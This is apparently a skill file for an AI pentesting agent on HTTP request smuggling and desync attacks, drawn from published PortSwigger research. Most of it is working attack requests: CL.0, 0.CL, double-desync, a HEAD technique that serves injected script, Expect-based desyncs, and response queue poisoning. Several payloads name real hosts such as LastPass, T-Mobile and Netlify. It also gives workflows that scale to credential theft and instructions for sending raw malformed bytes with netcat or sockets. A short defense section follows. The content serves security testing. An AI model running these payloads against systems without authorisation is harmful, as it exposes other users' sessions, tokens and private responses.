---
name: http-request-smuggling
description: Invoke this skill when testing for HTTP request smuggling / desync vulnerabilities across a front-end/back-end pair (proxy, CDN, or load balancer in front of an app server) — parser-discrepancy detection (V-H/H-V), CL.0, 0.CL, TE.0, double-desync, Expect-based desync (CVE-2025-32094/Akamai, T-Mobile, GitLab, Netlify), IIS /con early-response gadgets, and Response Queue Poisoning. Based on James Kettle's PortSwigger Research "HTTP/1.1 Must Die - The Desync Endgame" (Black Hat USA / DEF CON 33, 2025).
trigger: http request smuggling, desync, cl.0, te.cl, cl.te, http desync, request smuggling, h2 smuggling, te.0, expect desync, 0.cl, response queue poisoning, parser discrepancy, http1 smuggling, request smuggling burp
---

# HTTP Request Smuggling / Desync Attacks

## Core Concept

HTTP/1.1 fatal flaw: requests are concatenated on a shared TCP/TLS socket with **no delimiter** and **multiple ways to specify length**. Front-end proxy and back-end server may disagree on where one request ends → attacker poisons the connection with a malicious prefix that gets prepended to the next user's request.

**Four length interpretation modes:**
| Code | Meaning |
|------|---------|
| CL | Content-Length header |
| TE | Transfer-Encoding: chunked |
| 0 | Implicit-zero (no body expected) |
| H2 | HTTP/2 built-in framing |

**Attack notation:** `FRONTEND.BACKEND` — e.g. CL.0 = front-end uses Content-Length, back-end ignores it.

---

## Attack Classes Timeline

| Year | Class | Technique |
|------|-------|-----------|
| 2019 | CL.TE / TE.CL | Classic parser discrepancy |
| 2021 | H2.CL / H2.TE | HTTP/2 downgrading |
| 2022 | CL.0 / H2.0 | Endpoints that ignore CL |
| 2024 | TE.0 | Dechunking desync |
| 2025 | TE.TE | Chunk extensions |
| 2025 | **0.CL** | Expect + early-response gadget |
| 2025 | **Expect-based** | Vanilla + obfuscated Expect header |

---

## Parser Discrepancy Detection

**Tool:** HTTP Request Smuggler v3.0 (Burp Suite extension)
- Sends requests with partially-hidden/masked headers
- Three analysis elements: header permutation, strategy, and duplicate value combinations
- Reports V-H and H-V discrepancies

### V-H vs H-V Discrepancy

**Visible-Hidden (V-H):** Masked header visible to front-end, hidden from back-end
- Exploit: CL.0 (hide Content-Length from back-end) or TE.CL
- Preferred exploit: **CL.0** — much less likely to be blocked by WAF

**Hidden-Visible (H-V):** Masked header hidden from front-end, visible to back-end
- Classic exploit: CL.TE (but blocked by AWS Desync Guardian)
- Alternative: H2.TE desync (Thomas Stacey bypass)
- IIS behind ALB: header smuggling for IP spoofing / auth bypass

### Detection Example (V-H)
```http
GET / HTTP/1.1
Host: target.com          → 200 OK

GET / HTTP/1.1
 Host: target.com         → 503 (unique response)

GET / HTTP/1.1
Xost: target.com          → 200 OK (different masked header = no change)
```
Different response to ` Host` vs `Xost` = V-H discrepancy confirmed.

### High-Risk Parsing Detection
```http
POST / HTTP/1.1\r\n
Content-Length: 22\r\n
A: B\r
\n
\n
Expect: 100-continue\r\n
```
If server responds `100 Continue` → treats `\n\n` as header terminator → exploitable behind proxy (RFC-9112: server MAY recognize `\n` as line terminator).

---

## CL.0 Desync

Front-end uses Content-Length; back-end ignores it (treats all requests as having no body).

```http
GET /style.css HTTP/1.1
Host: target.com
Foo: bar
Content-Length: 23

GET /404 HTTP/1.1
X: y
```

Front-end forwards full request including orange body. Back-end ignores CL, treats orange payload as the start of the next request → next user gets a 404.

**If GET body rejected:** Switch to `OPTIONS` method.

---

## 0.CL Desync

Back-end uses Content-Length; front-end ignores it.

### The Deadlock Problem

```http
GET /Logon HTTP/1.1
Host: target.com
Content-Length: 7

GET /404 HTTP/1.1
X: Y
```

Back-end waits for 7-byte body that never arrives (front-end already forwarded everything). Front-end waits for back-end response. **Deadlock → connection timeout.**

### Breaking the Deadlock: Early-Response Gadgets

Need a URL where the back-end **responds before reading the body**:

**IIS — Windows reserved names (CON, NUL, AUX, PRN, COM1-9, LPT1-9):**
```http
GET /con HTTP/1.1       # or /nul, /aux, /prn
Host: target.com
Content-Length: 7

GET / HTTP/1.1
Host: target.com
```
IIS hits OS exception, responds immediately, leaves connection open → back-end treats second request's bytes as the body of the first request.

**nginx — static files respond before body complete**

**Server-level redirects** also work as early-response gadgets.

**Apache — does NOT work** (closes connection on error, breaking the chain).

### Proving 0.CL (Controllable Response)

```http
GET /con HTTP/1.1
Host: target.com
Content-Length: 20

HTTP/1.1 200 OK
GET / HTTP/1.1
X: yGET /wrtz HTTP/1.1
Host: target.com
```

If the victim request gets a 302 to `/Logon?ReturnUrl=%2fwrtz` → confirmed 0.CL.

---

## Double-Desync: Converting 0.CL → CL.0

0.CL alone can only poison *your own* victim request — you can't inject payload into *other users'* requests. To do that, convert 0.CL into CL.0 via a double-desync:

1. **Request 1** (attacker): 0.CL desync poisons the connection, converting Request 2 into a CL.0 attack
2. **Request 2** (via poisoned connection): CL.0 desync poisons the *next user's* request with malicious prefix
3. **Victim request**: receives the malicious prefix

**Key challenge:** Front-end servers append unpredictable headers (client IP, etc.). Use input reflection to discover injected header length, then position smuggled request *before* the injection point:

```http
POST /nul HTTP/1.1
Content-length: 92

HTTP/1.1 200 OK
GET /z HTTP/1.1
Content-Length: 180
Foo: GET /y HTTP/1.1
# front-end appended header lands here, before our next request
POST /index.asp HTTP/1.1
Content-Length: 201
param=value
GET / HTTP/1.1
Host: target.com
```

**HEAD technique to serve malicious JS:**
```http
POST /nul HTTP/1.1
Content-length: 44

HTTP/1.1 200 OK
GET /aa HTTP/1.1
Content-Length: 150
Foo: GET /bb HTTP/1.1
Host: target.com
HEAD /index.asp HTTP/1.1
Host: target.com
GET /?<script>alert(1 HTTP/1.1
X: Y
```

---

## Expect-Based Desync Attacks

The `Expect: 100-continue` header causes servers to respond before receiving the body. This creates new desync classes.

### Why Expect Is Dangerous
- Breaks HTTP clients/parsers (second header block surprises front-ends)
- Causes memory disclosure (servers leak buffer contents in error responses)
- Bypasses response header removal (second header block contains stripped headers)
- Can cause deadlocks, 504s, or information disclosure on its own

### Memory Disclosure via Expect
```http
POST / HTTP/1.1
Host: target.com
Expect: 100-continue
Content-Length: 1

X
```
Some servers leak memory in the 100 Continue response body — hotel names, text fragments, Bearer tokens, Transfer-Encoding values seen in prior requests.

### Response Header Bypass via Expect
```http
POST /file.js HTTP/1.1
Host: app.netlify.com
Expect: 100-continue

# Returns:
HTTP/1.1 100 Continue
Server: Netlify                    # stripped in normal responses
X-Nf-Request-Id: <value>          # internal header exposed
HTTP/1.1 200 OK
X-Bb-Account-Id: ...              # 12+ internal headers exposed
```

---

## Expect-Based Desync Case Studies

### 0.CL via Vanilla Expect (T-Mobile — $12,000)

Front-end gets confused by back-end's non-100 reply and forgets to forward the body.

```http
GET /logout HTTP/1.1
Host: staging.t-mobile.com
Expect: 100-continue
Content-Length: 291

# Body contains second request that poisons next victim
GET / HTTP/1.1
Host: staging.t-mobile.com
Content-Length: 100
GET / HTTP/1.1
Host: staging.t-mobile.com

GET https://psres.net/assets HTTP/1.1
X: y
```

Victim's next GET gets a 301 redirect to attacker's domain.

### 0.CL via Obfuscated Expect (Gitlab h1.sec — $7,000)

Non-standard Expect value triggers desync on some servers:
```http
GET / HTTP/1.1
Content-Length: 686
Expect: y 100-continue
```

Used for **Response Queue Poisoning** — server sends random other users' responses to attacker. Required 27,000 requests on low-traffic target but yielded access to another researcher's bug report video.

### CL.0 via Vanilla Expect (Netlify CDN)

```http
POST /images/ HTTP/1.1
Host: netlify-client.com
Expect: 100-continue
Content-Length: 64

GET /letter-picker HTTP/1.1
Host: netlify-client.com
```

Triggered continuous stream of responses from **all Netlify-hosted websites** — third-party user credentials, auth tokens, page content.

### CL.0 via Obfuscated Expect (Akamai CDN — CVE-2025-32094)

Newline inside Expect header value:
```http
OPTIONS /anything HTTP/1.1
Host: auth.lastpass.com
Expect:
100-continue
Content-Length: 39

GET / HTTP/1.1
Host: www.sky.com
X: X
```

- Affected **all Akamai CDN customers** (Akamai Ghost platform) — potentially millions of sites
- Akamai's own bounty for this specific report was $9,000; the whole "HTTP/1.1 Must Die"
  research campaign (this finding plus the Cloudflare/Netlify/LastPass/GitLab/T-Mobile cases
  in this file) totaled over $350,000 across programs — treat any more granular per-program
  figure as approximate and confirm against the published whitepaper before citing it in a report
- CVE-2025-32094 — ~65 days from report to full resolution

---

## Response Queue Poisoning (RQP)

High-impact attack: server sends every user a random response intended for a different user.

**Requirements:** CL.0 or 0.CL desync + persistent connection pool + sufficient traffic

**Effect:** Users receive each other's responses — authentication tokens, session cookies, private content.

**Technique:** Send a partial request that matches the content-length of the response queue entry you want to receive.

---

## Tooling

**No Burp Suite in ARTEX's container.** HTTP Request Smuggler and Turbo Intruder below are
Burp extensions with no standalone/headless equivalent here — read them for the detection
logic, not as runnable commands. `curl` often isn't enough either for the actual probes: its
HTTP client validates/normalizes requests and will refuse to send some of the malformed
framing these attacks rely on. Use raw TCP instead — `nc`/`ncat` (netcat-openbsd is
installed) or a short Python `socket` script to write the exact probe bytes, read the raw
response, and keep the connection open for the follow-up "victim" request on the *same*
socket (desync only works within one persistent connection).

### HTTP Request Smuggler v3.0 (Burp Extension)
```
BApp Store → HTTP Request Smuggler
```
Scans for V-H and H-V discrepancies. Reports:
- Parser discrepancy type
- "Mystery 400" (likely 0.CL exploitable)
- High-risk parsing (non-standard line termination)

### Turbo Intruder — 0cl-find-offset
Discovers the length of front-end-injected headers:
```
turbo-intruder/resources/examples/0cl-find-offset.py
```

### Manual Testing Pattern
```bash
# Send probe with Burp Repeater, then immediately send victim request
# Group tab → send in sequence (single connection)
# Watch for victim receiving unexpected response
```

---

## Exploitation Workflows

### CL.0 Workflow
1. Detect V-H discrepancy with HTTP Request Smuggler
2. Send CL.0 probe — confirm victim gets different response
3. Identify gadget (redirect, XSS, JS file, cache-poisonable resource)
4. Scale to cache poisoning or credential theft

### 0.CL Workflow
1. Detect H-V discrepancy
2. Find early-response gadget (IIS: `/con`, `/nul`; nginx: static files; redirects)
3. Prove with controllable response (adjust Content-Length to slice victim request)
4. Use double-desync to convert to CL.0 for full attack
5. Use HEAD technique to inject malicious JS into static file responses

### Expect-Based Workflow
```bash
# Probe 1: vanilla Expect
curl -X POST https://target.com/api -H "Expect: 100-continue" -H "Content-Length: 10" -d "AAAA"

# Probe 2: obfuscated Expect
curl -X OPTIONS https://target.com/ -H $'Expect:\n100-continue' -H "Content-Length: 5"

# Probe 3: space-prefixed value
curl -X POST https://target.com/ -H "Expect: y 100-continue" -H "Content-Length: 5"
```

Watch for:
- Memory fragments in 100 Continue response
- 504 Gateway Timeout (deadlock = back-end reading)  
- Different response vs no-Expect baseline = discrepancy

---

## IIS Windows Reserved Names

Any folder mapped to filesystem will trigger IIS early-response on these paths:
```
/con  /prn  /aux  /nul
/com1 /com2 /com3 /com4 /com5 /com6 /com7 /com8 /com9
/lpt1 /lpt2 /lpt3 /lpt4 /lpt5 /lpt6 /lpt7 /lpt8 /lpt9
```

Also works in subdirectories:
```
/static/con
/assets/nul
/api/prn
```

---

## AWS ALB + IIS (H-V Discrepancy)

ALB passes through malformed Host headers that IIS rejects → H-V discrepancy.

**Fix (if you control ALB):**
```
routing.http.drop_invalid_header_fields.enabled = true
routing.http.desync_mitigation_mode = strictest
```

Even after TE bypass fix, still exploitable for **header smuggling** (IP spoofing, auth bypass).

---

## Defense

### Kill HTTP/1.1 Upstream (Best)
Enable upstream HTTP/2 on proxy:
- **Supported:** HAProxy, F5 Big-IP, Google Cloud, Imperva, Apache (experimental)
- **Not yet supported (2025):** nginx, Akamai, CloudFront, Fastly

Note: HTTP/2 **downgrading** (H2 → H1.1 for upstream) provides almost zero security benefit and adds H2-specific desync vectors.

### Survive with HTTP/1.1
```
1. Enable all normalization/validation on front-end server
2. Enable validation on back-end server  
3. Prefer Apache or nginx over niche servers
4. Regular scans with HTTP Request Smuggler
5. Disable upstream connection reuse
6. Reject GET/HEAD/OPTIONS requests that contain a body
7. Don't trust WAF claims to stop desync attacks
```

### AWS ALB Hardening
```
routing.http.drop_invalid_header_fields.enabled = true
routing.http.desync_mitigation_mode = strictest
```

---

## Quick Reference

| Scenario | Attack | Gadget Needed |
|----------|--------|---------------|
| V-H discrepancy, no WAF | CL.0 | None |
| H-V discrepancy, ALB | H2.TE | None |
| IIS behind H-V front-end | 0.CL double-desync | /con, /nul |
| Any server with Expect | 0.CL or CL.0 | None |
| Low traffic target | Response Queue Poisoning | Persistence + time |
| Cached static resources | Cache poisoning via smuggling | Cache hit |
